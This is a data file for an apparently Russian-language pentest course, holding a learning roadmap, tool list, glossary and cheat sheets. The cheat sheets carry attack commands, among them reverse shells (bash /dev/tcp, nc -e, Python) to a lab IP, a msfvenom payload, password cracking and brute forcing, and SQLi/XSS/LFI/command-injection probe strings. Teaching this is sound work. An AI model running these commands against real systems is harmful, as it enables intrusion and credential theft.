/* Дополнительные материалы: роадмап, шпаргалки, глоссарий, инструменты */
window.EXTRAS = {
  roadmap: [
    {
      level: 'Этап 0 · Старт', time: '2–3 недели',
      title: 'Фундамент и лаборатория',
      desc: 'Не пропускай этот этап ради «интересного». Без базы дальше будет каша. Настрой мышление, разберись с этикой и собери лабораторию, в которой проведёшь весь путь.',
      mods: ['intro-mindset', 'lab-setup', 'ethics-law'],
      skills: ['Триада CIA, модель угроз, STRIDE', 'Своя виртуальная лаборатория с Kali и мишенями', 'Понимание границ закона и этики']
    },
    {
      level: 'Этап 1 · База', time: '2–3 месяца',
      title: 'Сети и операционные системы',
      desc: 'Кровь и кости всего остального. Пока не понимаешь, как ходят пакеты и как устроены Linux/Windows, любая атака будет магией, а не инженерией.',
      mods: ['net-models', 'net-protocols', 'net-analysis', 'linux-cli', 'linux-admin-privesc', 'win-internals', 'win-auth-privesc'],
      skills: ['OSI/TCP-IP, TCP-рукопожатие, DNS, HTTP', 'Уверенный Linux CLI и права/privesc', 'Внутренности Windows, PowerShell, NTLM/Kerberos', 'Wireshark и анализ трафика']
    },
    {
      level: 'Этап 2 · Ядро навыков', time: '3–4 месяца',
      title: 'Крипта, разведка и веб',
      desc: 'Веб — крупнейшая поверхность атаки и лучший вход в практический хакинг. Крипта и OSINT дают контекст. Здесь ты впервые начнёшь реально находить уязвимости.',
      mods: ['crypto-basics', 'crypto-applied', 'recon-passive', 'web-owasp', 'web-injection', 'web-xss-auth'],
      skills: ['Симметрика/асимметрика, хеши, TLS/PKI', 'OSINT и разведка инфраструктуры', 'OWASP Top 10 на практике', 'SQLi, XSS, IDOR, Burp Suite']
    },
    {
      level: 'Этап 3 · Наступление', time: '3–5 месяцев',
      title: 'Эксплуатация и Active Directory',
      desc: 'Превращаем уязвимости в доступ и учимся ходить по корпоративной сети. AD — то, через что взламывают реальные компании. Здесь рождается пентестер.',
      mods: ['exploit-frameworks', 'exploit-binary', 'ad-attacks'],
      skills: ['Metasploit, эксплойты, пост-эксплуатация', 'Основы бинарной эксплуатации', 'Атаки и защита Active Directory, BloodHound']
    },
    {
      level: 'Этап 4 · Специализация', time: '4–6 месяцев',
      title: 'Реверс, малварь, защита, облака',
      desc: 'Широкий разворот: наступление, защита, анализ кода, современная инфраструктура. Здесь ты нащупаешь, что тебе по-настоящему интересно, и начнёшь углубляться.',
      mods: ['re-basics', 'malware-analysis', 'soc-detection', 'dfir', 'cloud-sec', 'wifi-mobile'],
      skills: ['Реверс в Ghidra, анализ малвари', 'SOC, SIEM, MITRE ATT&CK, DFIR', 'Облачная и контейнерная безопасность', 'Wi-Fi и мобильная безопасность']
    },
    {
      level: 'Этап 5 · Мастерство', time: 'непрерывно',
      title: 'Red Team, AppSec и карьера',
      desc: 'Верхние этажи: имитация реального противника, встраивание безопасности в разработку, построение карьеры. Дальше — бесконечная практика, CTF, bug bounty и специализация до уровня гуру.',
      mods: ['redteam-ops', 'secure-dev', 'career-path'],
      skills: ['Red Team операции, C2, соцынженерия', 'DevSecOps, безопасный код, цепочка поставок', 'Портфолио, сертификации, собеседования', 'CTF и bug bounty как образ жизни']
    }
  ],

  cheatsheets: [
    {
      icon: '🌐', title: 'Сеть и сканирование (nmap)',
      html: `<pre><code># обнаружение живых хостов
nmap -sn 192.168.1.0/24
# быстрый скан топ-портов
nmap -F 10.10.10.5
# SYN-скан всех портов + версии сервисов
sudo nmap -sS -sV -p- 10.10.10.5
# агрессивный: версии, ОС, скрипты, трассировка
nmap -A 10.10.10.5
# скрипты поиска уязвимостей
nmap --script vuln 10.10.10.5
# UDP-скан ключевых портов
sudo nmap -sU --top-ports 20 10.10.10.5
# вывод во все форматы
nmap -sV -oA scan 10.10.10.5</code></pre>
<pre><code># быстрая диагностика соединения
ping -c3 target
traceroute target
dig target A / MX / NS
ss -tulpn            # слушающие порты локально
curl -v http://target</code></pre>`
    },
    {
      icon: '🐧', title: 'Linux: выживание и privesc',
      html: `<pre><code># кто я и что мне можно
id; whoami; sudo -l
# базовая разведка системы
uname -a; cat /etc/os-release
cat /etc/passwd; cat /etc/crontab
# поиск SUID-бинарников (privesc)
find / -perm -4000 2>/dev/null
# файлы, доступные на запись
find / -writable -type f 2>/dev/null | grep -v /proc
# поиск паролей в файлах
grep -rEi "password|passwd|secret" /etc 2>/dev/null
# автоматическая разведка
./linpeas.sh | tee lp.txt</code></pre>
<pre><code># обработка текста
grep -i error log | wc -l
awk -F: '{print $1}' /etc/passwd
cat access.log | awk '{print $1}' | sort | uniq -c | sort -rn | head
sed -n '10,20p' file
# следить за логом
tail -f /var/log/auth.log</code></pre>`
    },
    {
      icon: '🪟', title: 'Windows / PowerShell',
      html: `<pre><code># разведка (PowerShell)
whoami /all
whoami /priv
Get-LocalUser
Get-LocalGroupMember Administrators
Get-NetTCPConnection -State Listen
Get-Process -IncludeUserName
# службы и их пути (privesc)
Get-CimInstance win32_service | Select Name,StartName,PathName
# автозапуск
Get-ItemProperty "HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"</code></pre>
<pre><code># cmd классика
whoami /priv
net user
net localgroup administrators
systeminfo
tasklist /v
sc qc &lt;service&gt;
# домен
net user /domain
net group "Domain Admins" /domain</code></pre>`
    },
    {
      icon: '🕸️', title: 'Веб-пентест',
      html: `<pre><code># перебор директорий/файлов
gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt
ffuf -u http://target/FUZZ -w wordlist.txt
# поддомены
ffuf -u http://target -H "Host: FUZZ.target" -w subs.txt
# базовые пробы (в лаборатории!)
# SQLi:   '  OR '1'='1   ' UNION SELECT 1,2,3-- -
# XSS:    &lt;script&gt;alert(1)&lt;/script&gt;   &lt;img src=x onerror=alert(1)&gt;
# LFI:    ../../../../etc/passwd
# CMD:    ; id    &amp;&amp; whoami    $(sleep 5)
# автоматизация SQLi из запроса Burp
sqlmap -r req.txt -p id --batch --dbs</code></pre>`
    },
    {
      icon: '🔓', title: 'Пароли и хеши',
      html: `<pre><code># определить тип хеша
hashid '$1$...'
# John the Ripper
john --wordlist=rockyou.txt hashes.txt
john --show hashes.txt
# hashcat (примеры режимов -m)
hashcat -m 0 hashes.txt rockyou.txt      # MD5
hashcat -m 100 hashes.txt rockyou.txt    # SHA1
hashcat -m 1000 hashes.txt rockyou.txt   # NTLM
hashcat -m 13100 hashes.txt rockyou.txt  # Kerberoast (TGS)
hashcat -m 18200 hashes.txt rockyou.txt  # AS-REP
# брутфорс сервисов
hydra -l admin -P rockyou.txt ssh://10.10.10.5</code></pre>`
    },
    {
      icon: '🐚', title: 'Reverse shell и стабилизация',
      html: `<pre><code># listener на атакующем
nc -lvnp 4444

# reverse shells (с цели, в лаборатории)
bash -i &gt;&amp; /dev/tcp/10.10.10.1/4444 0&gt;&amp;1
nc -e /bin/sh 10.10.10.1 4444
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.10.10.1",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/sh"])'

# стабилизация «тупого» shell
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z -> stty raw -echo; fg -> Enter -> export TERM=xterm

# генерация нагрузки
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.10.1 LPORT=4444 -f elf -o sh.elf</code></pre>`
    },
    {
      icon: '🛡️', title: 'Blue Team: логи и детект',
      html: `<pre><code># ключевые Windows Event ID
# 4624 успешный вход | 4625 неудачный | 4672 привилегии
# 4688 создание процесса | 4720 создан пользователь
# Sysmon 1 процесс | 3 сеть | 11 создан файл | 13 реестр

# KQL (Sentinel/Defender) — всплеск неудачных входов
SecurityEvent
| where EventID == 4625
| summarize count() by IpAddress, bin(TimeGenerated, 5m)
| where count_ > 20</code></pre>
<pre><code># Linux — разбор auth.log
grep "Failed password" /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn
# кто успешно входил по ssh
grep "Accepted" /var/log/auth.log</code></pre>`
    }
  ],

  tools: [
    {
      icon: '🔎', group: 'Разведка',
      items: [
        { name: 'nmap', what: 'сканер портов и сервисов', cmd: 'nmap -sV -sC target' },
        { name: 'masscan', what: 'сверхбыстрый сканер портов', cmd: 'masscan -p1-65535 10.0.0.0/8 --rate 10000' },
        { name: 'subfinder', what: 'поиск поддоменов (пассивно)', cmd: 'subfinder -d target.com' },
        { name: 'amass', what: 'глубокая разведка DNS/инфраструктуры', cmd: 'amass enum -d target.com' },
        { name: 'theHarvester', what: 'сбор email, имён, хостов', cmd: 'theHarvester -d target.com -b all' },
        { name: 'whatweb', what: 'определение технологий сайта', cmd: 'whatweb target.com' },
        { name: 'shodan', what: 'поисковик устройств в интернете', cmd: 'shodan search apache' }
      ]
    },
    {
      icon: '🕸️', group: 'Веб',
      items: [
        { name: 'Burp Suite', what: 'перехватывающий прокси, ядро веб-пентеста', cmd: 'burpsuite' },
        { name: 'OWASP ZAP', what: 'бесплатная альтернатива Burp, DAST', cmd: 'zaproxy' },
        { name: 'ffuf', what: 'быстрый фаззер веб-контента', cmd: 'ffuf -u http://t/FUZZ -w list.txt' },
        { name: 'gobuster', what: 'перебор директорий/поддоменов', cmd: 'gobuster dir -u http://t -w list.txt' },
        { name: 'sqlmap', what: 'автоматизация SQL-инъекций', cmd: 'sqlmap -u "http://t?id=1" --batch' },
        { name: 'nuclei', what: 'сканер уязвимостей по шаблонам', cmd: 'nuclei -u http://target' },
        { name: 'nikto', what: 'сканер веб-сервера', cmd: 'nikto -h http://target' }
      ]
    },
    {
      icon: '💥', group: 'Эксплуатация и пароли',
      items: [
        { name: 'Metasploit', what: 'фреймворк эксплуатации', cmd: 'msfconsole' },
        { name: 'msfvenom', what: 'генератор полезных нагрузок', cmd: 'msfvenom -p ... -f exe -o p.exe' },
        { name: 'searchsploit', what: 'поиск по базе эксплойтов', cmd: 'searchsploit apache 2.4.49' },
        { name: 'hashcat', what: 'GPU-подбор хешей', cmd: 'hashcat -m 1000 h.txt rockyou.txt' },
        { name: 'John the Ripper', what: 'взлом паролей', cmd: 'john --wordlist=rockyou.txt h.txt' },
        { name: 'hydra', what: 'брутфорс сетевых сервисов', cmd: 'hydra -l u -P list ssh://target' }
      ]
    },
    {
      icon: '🏢', group: 'Active Directory',
      items: [
        { name: 'BloodHound', what: 'граф атак на AD', cmd: 'bloodhound-python -u u -p p -d dom -c all' },
        { name: 'impacket', what: 'набор скриптов для AD/SMB', cmd: 'GetUserSPNs.py dom/u:p -request' },
        { name: 'nxc (crackmapexec)', what: 'массовый опрос/атаки по сети', cmd: 'nxc smb 10.0.0.0/24 -u u -p p' },
        { name: 'Responder', what: 'перехват/relay NTLM в сети', cmd: 'responder -I eth0' },
        { name: 'PowerView', what: 'разведка AD из PowerShell', cmd: 'Get-NetUser -SPN' }
      ]
    },
    {
      icon: '🔬', group: 'Реверс и малварь',
      items: [
        { name: 'Ghidra', what: 'дизассемблер + декомпилятор', cmd: 'ghidraRun' },
        { name: 'gdb (+pwndbg)', what: 'отладчик', cmd: 'gdb ./binary' },
        { name: 'radare2 / rizin', what: 'реверс из терминала', cmd: 'r2 -A ./binary' },
        { name: 'strings', what: 'читаемые строки в файле', cmd: 'strings -n 8 sample' },
        { name: 'Volatility', what: 'анализ дампов памяти', cmd: 'vol -f mem.raw windows.pslist' },
        { name: 'jadx', what: 'декомпилятор Android APK', cmd: 'jadx-gui app.apk' }
      ]
    },
    {
      icon: '🛡️', group: 'Защита и анализ',
      items: [
        { name: 'Wireshark', what: 'анализ сетевого трафика', cmd: 'wireshark' },
        { name: 'tcpdump', what: 'захват пакетов в терминале', cmd: 'tcpdump -n -i eth0 -w cap.pcap' },
        { name: 'Wazuh / ELK', what: 'открытый SIEM', cmd: '—' },
        { name: 'Sysmon', what: 'детальная телеметрия Windows', cmd: 'sysmon -i config.xml' },
        { name: 'Autopsy', what: 'дисковая форензика', cmd: 'autopsy' },
        { name: 'trivy', what: 'сканер образов/зависимостей', cmd: 'trivy image myapp:latest' },
        { name: 'gitleaks', what: 'поиск секретов в коде', cmd: 'gitleaks detect' }
      ]
    }
  ],

  glossary: [
    { t: '0-day', d: 'Уязвимость, о которой ещё не знает вендор и на которую нет патча. Особо опасна, так как защиты нет.' },
    { t: 'AAA', d: 'Authentication, Authorization, Accounting — аутентификация (кто ты), авторизация (что можно), учёт (что делал).' },
    { t: 'AD (Active Directory)', d: 'Служба каталогов Microsoft для управления пользователями, компьютерами и правами в корпоративной сети.' },
    { t: 'AMSI', d: 'Antimalware Scan Interface — интерфейс Windows для проверки скриптов антивирусом в рантайме; частая цель обхода.' },
    { t: 'APT', d: 'Advanced Persistent Threat — продвинутый долговременный противник, обычно государственного уровня.' },
    { t: 'ASLR', d: 'Рандомизация адресного пространства — защита памяти, случайно располагающая области при запуске.' },
    { t: 'ATT&CK', d: 'База знаний MITRE о тактиках и техниках атакующих; общий язык между Red и Blue Team.' },
    { t: 'Beacon', d: 'Агент C2, периодически связывающийся с сервером управления за командами.' },
    { t: 'BloodHound', d: 'Инструмент, строящий граф связей Active Directory и находящий пути до Domain Admin.' },
    { t: 'Brute force', d: 'Перебор всех вариантов (паролей, ключей) до нахождения верного.' },
    { t: 'Buffer overflow', d: 'Запись за границы буфера, позволяющая перезаписать соседнюю память и захватить управление.' },
    { t: 'C2 (Command & Control)', d: 'Инфраструктура управления скомпрометированными хостами.' },
    { t: 'CIA Triad', d: 'Confidentiality, Integrity, Availability — три базовых свойства безопасности информации.' },
    { t: 'CSPRNG', d: 'Криптографически стойкий генератор случайных чисел; обязателен для ключей и токенов.' },
    { t: 'CSRF', d: 'Cross-Site Request Forgery — принуждение браузера жертвы выполнить действие без её ведома.' },
    { t: 'CVE', d: 'Уникальный идентификатор известной уязвимости (напр. CVE-2021-44228).' },
    { t: 'CVSS', d: 'Оценка серьёзности уязвимости от 0 до 10.' },
    { t: 'DAST', d: 'Динамическое тестирование безопасности работающего приложения (снаружи).' },
    { t: 'DCSync', d: 'Атака AD: имитация контроллера домена для выкачивания хешей паролей.' },
    { t: 'Defence in Depth', d: 'Эшелонированная защита из нескольких независимых слоёв.' },
    { t: 'DFIR', d: 'Digital Forensics & Incident Response — форензика и реагирование на инциденты.' },
    { t: 'DNS', d: 'Система, переводящая доменные имена в IP-адреса.' },
    { t: 'EDR', d: 'Endpoint Detection & Response — средство обнаружения и реагирования на хостах.' },
    { t: 'Exploit', d: 'Код или приём, превращающий уязвимость в реальную компрометацию.' },
    { t: 'Fuzzing', d: 'Подача случайных/некорректных данных для поиска ошибок и уязвимостей.' },
    { t: 'Hash', d: 'Односторонняя функция: из данных легко получить хеш, обратно — нельзя. Для целостности и паролей.' },
    { t: 'IDOR', d: 'Insecure Direct Object Reference — доступ к чужому объекту сменой идентификатора.' },
    { t: 'IOC', d: 'Indicator of Compromise — признак компрометации (хеш, IP, домен, файл).' },
    { t: 'IAM', d: 'Identity and Access Management — управление личностями и правами; в облаке это ключевой периметр.' },
    { t: 'Kerberoasting', d: 'Атака AD: получение сервисного билета и офлайн-подбор пароля сервисной учётки.' },
    { t: 'Kerberos', d: 'Протокол аутентификации через билеты, основной в доменах Windows.' },
    { t: 'Kill Chain', d: 'Модель этапов целенаправленной атаки от разведки до достижения цели.' },
    { t: 'LAPS', d: 'Решение Microsoft для уникальных паролей локального админа на каждой машине.' },
    { t: 'Lateral Movement', d: 'Перемещение атакующего между хостами внутри сети.' },
    { t: 'Least Privilege', d: 'Принцип: выдавать минимально необходимые права.' },
    { t: 'LFI / RFI', d: 'Local/Remote File Inclusion — включение локального/удалённого файла через уязвимый параметр.' },
    { t: 'LOLBins', d: 'Living off the Land Binaries — злоупотребление штатными утилитами ОС для атак.' },
    { t: 'Malware', d: 'Вредоносное ПО: ransomware, RAT, stealer, rootkit и др.' },
    { t: 'MFA', d: 'Многофакторная аутентификация — несколько независимых факторов для входа.' },
    { t: 'MITM', d: 'Man-in-the-Middle — атакующий встаёт между сторонами и перехватывает/подменяет трафик.' },
    { t: 'NTLM', d: 'Старый протокол аутентификации Windows на основе хешей; уязвим к Pass-the-Hash.' },
    { t: 'OSINT', d: 'Разведка по открытым источникам без прямого контакта с целью.' },
    { t: 'OWASP', d: 'Открытое сообщество, задающее стандарты веб-безопасности (в т.ч. Top 10).' },
    { t: 'Pass-the-Hash', d: 'Аутентификация по NT-хешу без знания пароля.' },
    { t: 'Payload', d: 'Полезная нагрузка — код, выполняемый после эксплуатации.' },
    { t: 'Persistence', d: 'Закрепление в системе, чтобы пережить перезагрузку и не потерять доступ.' },
    { t: 'Phishing', d: 'Соцынженерия через письма/сообщения с приманкой для кражи данных или доставки малвари.' },
    { t: 'Pivoting', d: 'Использование взломанного хоста как трамплина в недоступную напрямую сеть.' },
    { t: 'PKI', d: 'Инфраструктура открытых ключей: сертификаты, CA, цепочка доверия.' },
    { t: 'Privilege Escalation', d: 'Повышение прав от обычного пользователя до администратора/root/SYSTEM.' },
    { t: 'RCE', d: 'Remote Code Execution — выполнение произвольного кода на удалённой системе, тяжелейший исход.' },
    { t: 'Ransomware', d: 'Малварь, шифрующая данные и требующая выкуп.' },
    { t: 'Red / Blue / Purple Team', d: 'Атака / защита / их совместная работа для улучшения детекта.' },
    { t: 'Reverse Engineering', d: 'Разбор программы без исходного кода для понимания её работы.' },
    { t: 'Reverse Shell', d: 'Оболочка, где цель сама подключается к атакующему (обходит входящий файрвол).' },
    { t: 'ROP', d: 'Return-Oriented Programming — обход NX через переиспользование кусков существующего кода.' },
    { t: 'Salt', d: 'Случайная добавка к паролю перед хешированием; против rainbow tables.' },
    { t: 'SAST', d: 'Статический анализ безопасности исходного кода.' },
    { t: 'SCA', d: 'Software Composition Analysis — проверка сторонних зависимостей на известные уязвимости.' },
    { t: 'SIEM', d: 'Система сбора и корреляции логов безопасности для детекта.' },
    { t: 'Sigma', d: 'Открытый формат правил детекта, переносимый между SIEM.' },
    { t: 'SOC', d: 'Security Operations Center — центр мониторинга и реагирования.' },
    { t: 'SQLi', d: 'SQL Injection — внедрение SQL-кода через недоверенный ввод.' },
    { t: 'SSRF', d: 'Server-Side Request Forgery — принуждение сервера слать запросы куда не надо (в облаке — к метаданным).' },
    { t: 'SSTI', d: 'Server-Side Template Injection — инъекция в шаблонизатор, часто ведёт к RCE.' },
    { t: 'STRIDE', d: 'Мнемоника классов угроз для моделирования: Spoofing, Tampering, Repudiation, Info disclosure, DoS, Elevation.' },
    { t: 'Supply Chain Attack', d: 'Атака через зависимости, обновления или инструменты разработки.' },
    { t: 'TLS', d: 'Протокол шифрования канала; основа HTTPS.' },
    { t: 'TTP', d: 'Tactics, Techniques, Procedures — устойчивое поведение атакующего; вершина «пирамиды боли».' },
    { t: 'UAC', d: 'User Account Control — механизм Windows, требующий подтверждения повышения прав.' },
    { t: 'Vulnerability', d: 'Уязвимость — слабость, которую можно использовать.' },
    { t: 'WAF', d: 'Web Application Firewall — фильтр веб-трафика (L7) против атак вроде SQLi/XSS.' },
    { t: 'XSS', d: 'Cross-Site Scripting — внедрение JavaScript, выполняемого в браузере других пользователей.' },
    { t: 'Zero Trust', d: 'Модель «никому не доверяй по умолчанию, проверяй всех», включая внутренний трафик.' }
  ]
};
